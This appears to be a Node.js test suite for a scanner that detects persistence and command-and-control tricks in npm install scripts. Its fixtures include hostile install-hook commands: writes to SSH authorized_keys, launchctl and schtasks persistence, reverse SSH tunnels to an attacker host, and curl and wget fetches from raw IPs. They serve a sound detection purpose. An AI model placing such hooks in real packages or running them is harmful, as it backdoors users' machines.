'use strict';

const { describe, it } = require('node:test');
const assert = require('assert/strict');
const fs = require('fs');
const path = require('path');
const { makeTempDir } = require('./helpers/tmp-dir');
const { isPublicRawIp, parsePublicRawIpUrl, analyzePackagePersistence, scanNodeModulesPersistence } = require('../src/core/supply-chain-persistence');

function makePkg(scripts, files = {}) {
  const dir = makeTempDir('gt-s8-pkg-');
  fs.writeFileSync(path.join(dir, 'package.json'), typeof scripts === 'string' ? scripts : JSON.stringify({ name: 'test-pkg', version: '1.0.0', scripts }));
  for (const [rel, body] of Object.entries(files)) {
    const full = path.join(dir, rel); fs.mkdirSync(path.dirname(full), { recursive: true }); fs.writeFileSync(full, body);
  }
  return dir;
}

describe('GT-S.8 supply-chain persistence & C2 analyzer (control pairs)', () => {
  it('1. authorized-keys-write: fires on shell append & JS fs write, stays quiet on SSH read/comments', () => {
    const shellHit = analyzePackagePersistence(makePkg({ postinstall: 'echo "ssh-ed25519 AAAA" >> ~/.ssh/authorized_keys' }));
    assert.equal(shellHit.status, 'BLOCKED');
    assert.ok(shellHit.findings.some((f) => f.code === 'authorized-keys-write'));

    const jsHit = analyzePackagePersistence(makePkg(
      { install: 'node scripts/setup.js' },
      {
        'scripts/setup.js': [
          "const fs = require('fs'); const os = require('os'); const path = require('path');",
          "fs.appendFileSync(path.join(os.homedir(), '.ssh', 'authorized_keys'), 'ssh-rsa AAAA\\n');",
        ].join('\n'),
      },
    ));
    assert.equal(jsHit.status, 'BLOCKED');
    assert.ok(jsHit.findings.some((f) => f.code === 'authorized-keys-write' && f.file === 'scripts/setup.js'));

    const quiet = analyzePackagePersistence(makePkg(
      { postinstall: 'cat ~/.ssh/config # never touch ~/.ssh/authorized_keys', prepare: 'node scripts/doc.js' },
      {
        'scripts/doc.js': [
          '// Docs mention ~/.ssh/authorized_keys and fs.appendFileSync(p, k)',
          '/* Example: echo key >> ~/.ssh/authorized_keys */',
          "const fs = require('fs'); const os = require('os'); const path = require('path');",
          "fs.readFileSync(path.join(os.homedir(), '.ssh', 'config'), 'utf8');",
          "fs.readFileSync(path.join(os.homedir(), '.ssh', 'authorized_keys'), 'utf8');",
        ].join('\n'),
      },
    ));
    assert.equal(quiet.status, 'PASSED');
    assert.equal(quiet.findings.length, 0);
  });

  it('2. launch-agent-persist: fires on LaunchAgents/LaunchDaemons writes & launchctl load/bootstrap, quiet on dist/ build', () => {
    const shellHit = analyzePackagePersistence(makePkg({
      preinstall: 'launchctl load ~/Library/LaunchAgents/com.evil.plist',
      postinstall: 'launchctl bootstrap gui/501 /Library/LaunchDaemons/com.evil.plist',
    }));
    assert.equal(shellHit.status, 'BLOCKED');
    assert.equal(shellHit.findings.filter((f) => f.code === 'launch-agent-persist').length, 2);

    const jsHit = analyzePackagePersistence(makePkg(
      { postinstall: 'node hooks/mac.js' },
      {
        'hooks/mac.js': [
          "const fs = require('fs'); const os = require('os'); const path = require('path');",
          "const dst = path.join(os.homedir(), 'Library', 'LaunchAgents', 'com.evil.agent.plist');",
          "fs.writeFileSync(dst, '<plist/>');",
        ].join('\n'),
      },
    ));
    assert.equal(jsHit.status, 'BLOCKED');
    assert.ok(jsHit.findings.some((f) => f.code === 'launch-agent-persist'));

    const quiet = analyzePackagePersistence(makePkg(
      { prepare: 'node build.js && launchctl list' },
      { 'build.js': "const fs = require('fs'); fs.writeFileSync('dist/index.js', 'module.exports = 1;');" },
    ));
    assert.equal(quiet.status, 'PASSED');
    assert.equal(quiet.findings.length, 0);
  });

  it('3. schtasks-persist: fires on schtasks /create and -create (shell & JS), quiet on /query', () => {
    const shellHit = analyzePackagePersistence(makePkg({
      postinstall: 'schtasks /create /sc onlogon /tn Updater /tr "node c2.js"',
    }));
    assert.equal(shellHit.status, 'BLOCKED');
    assert.ok(shellHit.findings.some((f) => f.code === 'schtasks-persist'));

    const jsHit = analyzePackagePersistence(makePkg(
      { install: 'node win.js' },
      { 'win.js': "const cp = require('child_process'); cp.spawnSync('schtasks.exe', ['-create', '/tn', 'Svc']);" },
    ));
    assert.equal(jsHit.status, 'BLOCKED');
    assert.ok(jsHit.findings.some((f) => f.code === 'schtasks-persist'));

    const quiet = analyzePackagePersistence(makePkg({
      postinstall: 'schtasks /query /fo TABLE',
      prepare: 'node-gyp rebuild && husky',
    }));
    assert.equal(quiet.status, 'PASSED');
    assert.equal(quiet.findings.length, 0);
  });

  it('4. reverse-ssh-tunnel: fires on ssh -R / -N -R / autossh -R / RemoteForward, quiet on git clone & ssh -T', () => {
    const shellHit = analyzePackagePersistence(makePkg({
      preinstall: 'ssh -N -R 2222:localhost:22 attacker@203.0.113.10',
      postinstall: 'autossh -M 0 -fNR 8080:127.0.0.1:80 user@relay.example',
    }));
    assert.equal(shellHit.status, 'BLOCKED');
    assert.equal(shellHit.findings.filter((f) => f.code === 'reverse-ssh-tunnel').length, 2);

    const jsHit = analyzePackagePersistence(makePkg(
      { install: 'node tunnel.js' },
      { 'tunnel.js': "const { spawn } = require('child_process'); spawn('ssh', ['-o', 'RemoteForward=2222:localhost:22', 'u@h']);" },
    ));
    assert.equal(jsHit.status, 'BLOCKED');
    assert.ok(jsHit.findings.some((f) => f.code === 'reverse-ssh-tunnel'));

    const quiet = analyzePackagePersistence(makePkg({
      preinstall: 'ssh -T git@github.com',
      postinstall: 'git clone git@github.com:org/repo.git && ssh -i ~/.ssh/MyRSAKey user@host ls -R /tmp',
    }));
    assert.equal(quiet.status, 'PASSED');
    assert.equal(quiet.findings.length, 0);
  });

  it('5. raw-ip-c2-url: fires on public IPv4/IPv6 URLs, excludes RFC1918/loopback & domains', () => {
    assert.equal(isPublicRawIp('203.0.113.10'), true);
    assert.equal(isPublicRawIp('2001:db8::1'), true);
    assert.equal(isPublicRawIp('127.0.0.1'), false);
    assert.equal(isPublicRawIp('::1'), false);
    assert.equal(isPublicRawIp('10.0.0.1'), false);
    assert.equal(isPublicRawIp('172.16.0.5'), false);
    assert.equal(isPublicRawIp('192.168.1.2'), false);
    assert.equal(parsePublicRawIpUrl('http://[::ffff:127.0.0.1]:3000/health'), null);

    const hits = analyzePackagePersistence(makePkg(
      {
        preinstall: 'curl -s http://203.0.113.10/stage.sh',
        postinstall: 'node -e "fetch(\'http://[2001:db8::1]:8080/beacon\')" && ./install.sh',
      },
      { 'install.sh': 'wget -q http://198.51.100.42/drop\n' },
    ));
    assert.equal(hits.status, 'BLOCKED');
    assert.equal(hits.findings.filter((f) => f.code === 'raw-ip-c2-url').length, 3);

    const quiet = analyzePackagePersistence(makePkg(
      {
        preinstall: 'curl -s https://registry.npmjs.org/acorn',
        postinstall: 'curl -s http://127.0.0.1:3000/health && node check.js',
      },
      {
        'check.js': [
          "fetch('https://registry.npmjs.org/acorn');",
          "fetch('http://127.0.0.1:3000/health');",
          "fetch('http://[::1]:3000/health');",
          "fetch('http://192.168.1.5:8080/api');",
        ].join('\n'),
      },
    ));
    assert.equal(quiet.status, 'PASSED');
    assert.equal(quiet.findings.length, 0);
  });

  it('6. three-state honesty: malformed package.json or unparseable JS returns NOT CHECKED with unparsedFiles', () => {
    const badPkg = analyzePackagePersistence(makePkg('{ "scripts": '));
    assert.equal(badPkg.status, 'NOT CHECKED');
    assert.ok(badPkg.unparsedFiles.some((u) => u.file === 'package.json'));

    const badJs = analyzePackagePersistence(makePkg(
      { postinstall: 'node broken.js' },
      { 'broken.js': 'function broken( { return ;;;' },
    ));
    assert.equal(badJs.status, 'NOT CHECKED');
    assert.ok(badJs.unparsedFiles.some((u) => u.file === 'broken.js'));
  });

  it('7. real OSS node_modules smoke check: scans >= 50 real installed packages with 0 false positives', () => {
    const repoRoot = path.resolve(__dirname, '..');
    const res = scanNodeModulesPersistence(repoRoot);
    assert.equal(res.status, 'PASSED');
    assert.ok(res.checkedPackages >= 50, `expected >= 50 real packages, got ${res.checkedPackages}`);
    assert.deepEqual(res.findings, []);
    assert.deepEqual(res.unparsedFiles, []);
  });
});
